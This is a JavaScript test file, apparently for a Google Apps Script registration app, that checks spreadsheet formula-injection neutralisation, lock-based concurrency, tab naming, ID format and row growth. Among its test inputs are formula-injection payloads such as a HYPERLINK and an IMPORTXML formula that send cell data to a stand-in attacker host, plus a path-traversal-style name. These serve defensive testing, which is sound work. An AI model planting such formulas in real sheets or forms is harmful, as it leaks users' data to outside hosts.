// 시트 쓰기·동시성: R5 수식 무력화(setValues만), R9 tryLock, R11 탭 이름, R19 접수 번호 형식, 행 늘리기
'use strict';
const assert = require('assert');
const fx = require('./fixtures');

const RID = /^[A-Za-z0-9_-]{22}$/;

module.exports = (t) => {
  t('R5 수식 무력화 7종(= + - @ 전각 앞 공백 줄바꿈) → 시트 수식 0건, 값은 글자로 남음', () => {
    const F = fx.setup();
    const evil = ['=HYPERLINK("https://evil.example.com?"&A1,"x")', '+1+1', '-1+1', '@SUM(1)', '＝1+1', ' =1+1', '\n=1+1', '＋1', '－1', '＠A1', '　=1'];
    evil.forEach((v, i) => {
      const r = fx.apply(F, { name: '가상' + (10 + i), affiliation: v, position: v.slice(0, 40) });
      assert.strictEqual(r.code, 'ok', v + ' ' + JSON.stringify(r));
    });
    fx.survey(F, { s1: 5, s2: 5, t1: '=IMPORTXML("https://evil.example.com","//a")', t2: '\n+1' });
    assert.deepStrictEqual(F.H.rec.formulas, []);
    const rows = F.H.rows('a_', F.e);
    assert.ok(rows.every((r) => !String(r.affiliation).startsWith('#FORMULA')));
    assert.strictEqual(rows[0].affiliation, evil[0], "' 접두는 시트가 떼고 값은 그대로(B-9)");
    const raw = F.H.rec.raw.filter((v) => typeof v === 'string' && v.includes('1+1'));
    assert.ok(raw.length && raw.every((v) => v.startsWith("'")), '시트에 보낸 값은 모두 \' 접두');
  });

  t('R5 시트 쓰기는 setValues만(setValue·appendRow 0회), 일반 텍스트 서식', () => {
    const F = fx.setup();
    fx.apply(F); fx.sign(F); fx.survey(F);
    assert.strictEqual(F.H.rec.setValue, 0);
    assert.strictEqual(F.H.rec.appendRow, 0);
    for (const [k, sh] of F.H.sheets) assert.ok(sh._formats.some((f) => f[4] === '@'), k);
  });

  t('R5 neutral_: app/textsafe.neutralize_formula와 같은 규칙(이미 \' 로 시작하면 그대로)', () => {
    const F = fx.setup();
    const n = F.H.ctx.neutral_;
    const cases = [['=1', "'=1"], ['+1', "'+1"], ['-1', "'-1"], ['@a', "'@a"], ['＝1', "'＝1"], ['＋1', "'＋1"], ['－1', "'－1"], ['＠1', "'＠1"],
      [' =1', "' =1"], ['\t1', "'\t1"], ['\r1', "'\r1"], ['\n1', "'\n1"], ["'=1", "'=1"], [' 가상01', ' 가상01'], ['가상=1', '가상=1'],
      ['', ''], [null, ''], [undefined, ''], [12, '12'], [' =1', "' =1"], ['　+1', "'　+1"]];
    for (const [a, b] of cases) assert.strictEqual(n(a), b, JSON.stringify(a));
  });

  t('R9 tryLock 실패 → busy·행 없음·잠그지 않은 잠금을 풀지 않음', () => {
    const F = fx.setup();
    F.H.lock.failNext = 1;
    const r = fx.apply(F);
    assert.strictEqual(r.code, 'busy');
    assert.strictEqual(F.H.rows('a_', F.e).length, 0);
    assert.strictEqual(F.H.lock.held, false);
    assert.strictEqual(F.H.lock.releaseUnheld, 0);
    assert.strictEqual(F.post({ op: 'count', e: F.e }).busy.apply, 1);
    assert.strictEqual(fx.apply(F).code, 'ok');
    assert.strictEqual(F.H.lock.held, false, '성공 뒤에도 잠금 해제');
  });

  t('R9 busy 재시도: 같은 sid로 다시 내면 한 번만 기록(두 번 들어가지 않음)', () => {
    const F = fx.setup();
    const ctx = fx.open(F, 'a');
    F.H.clock.advance(3500);
    const p = fx.payloadFor(F, ctx, { fields: { name: '가상01', affiliation: '가상기관' }, consent: { collect: true, abroad: true, age14: true } });
    F.H.lock.failNext = 1;
    assert.strictEqual(F.H.submit(p).code, 'busy');
    assert.strictEqual(F.H.submit(p).code, 'ok');
    assert.strictEqual(F.H.submit(p).code, 'resent');
    assert.strictEqual(F.H.rows('a_', F.e).length, 1);
  });

  t('R9 관리 요청도 잠금 실패면 busy(config·purge·close·rotate)', () => {
    const F = fx.setup();
    for (const b of [{ op: 'close', e: F.e, kind: 'apply' }, { op: 'purge', e: F.e, all: true, confirm: 'DELETE ' + F.e }, { op: 'rotate', e: F.e, link_v: 5 }]) {
      F.H.lock.failNext = 1;
      assert.strictEqual(F.post(b).code, 'busy', b.op);
    }
    assert.strictEqual(JSON.parse(F.H.props.get('ev:' + F.e)).pages.apply.status, 'open');
  });

  t('R11 탭 이름은 서버가 지음(a_/s_/v_ + 페이지 id), 참석자 입력이 이름에 들지 않음', () => {
    const F = fx.setup();
    fx.apply(F, { name: '../a_pTest00002', affiliation: 'v_pTest00001' }); fx.sign(F); fx.survey(F);
    assert.deepStrictEqual([...F.H.sheets.keys()].sort(), ['a_' + F.e, 's_' + F.e, 'v_' + F.e]);
    assert.deepStrictEqual(F.H.sheets.get('a_' + F.e)._rows[0], F.H.cols('apply'), '머리 행 = 열 스키마');
  });

  t('R19 웹 앱이 내는 rid·root·supersedes는 22자 형식, ref는 명단 id 형식, 첫 글자 - 없음', () => {
    const F = fx.setup();
    for (let i = 0; i < 30; i++) fx.apply(F, { name: '가상' + (10 + (i % 7)), phone: '010-0000-00' + (10 + (i % 7)) });
    const rows = F.H.rows('a_', F.e);
    rows.forEach((r) => { assert.match(r.rid, RID); assert.match(r.root, RID); if (r.supersedes) assert.match(r.supersedes, RID); assert.notStrictEqual(r.rid[0], '-'); });
    for (let i = 0; i < 200; i++) { const x = F.H.ctx.newRid_(); assert.match(x, RID); assert.notStrictEqual(x[0], '-'); }
  });

  t('행이 1,000을 넘으면 시트 행을 늘리고 계속 씀', () => {
    const F = fx.setup({ apply: { max: 5000 } });
    const sh = () => F.H.sheets.get('a_' + F.e);
    fx.apply(F);
    sh()._maxRows = 3;                                              // 작은 격자로 경계를 흉내
    for (let i = 0; i < 4; i++) assert.strictEqual(fx.apply(F, { name: '가상' + (20 + i) }, { contact: false }).code, 'ok');
    assert.strictEqual(F.H.rows('a_', F.e).length, 5);
    assert.ok(sh()._maxRows >= 6);
  });

  t('Code.gs는 console·Logger로 아무것도 남기지 않음(실행 기록에 값 없음)', () => {
    const F = fx.setup();
    fx.apply(F); fx.sign(F); fx.survey(F); F.post({ op: 'ping' }); F.post({ op: 'export', e: F.e, kind: 'apply' });
    assert.deepStrictEqual(F.H.rec.logs, []);
  });
};
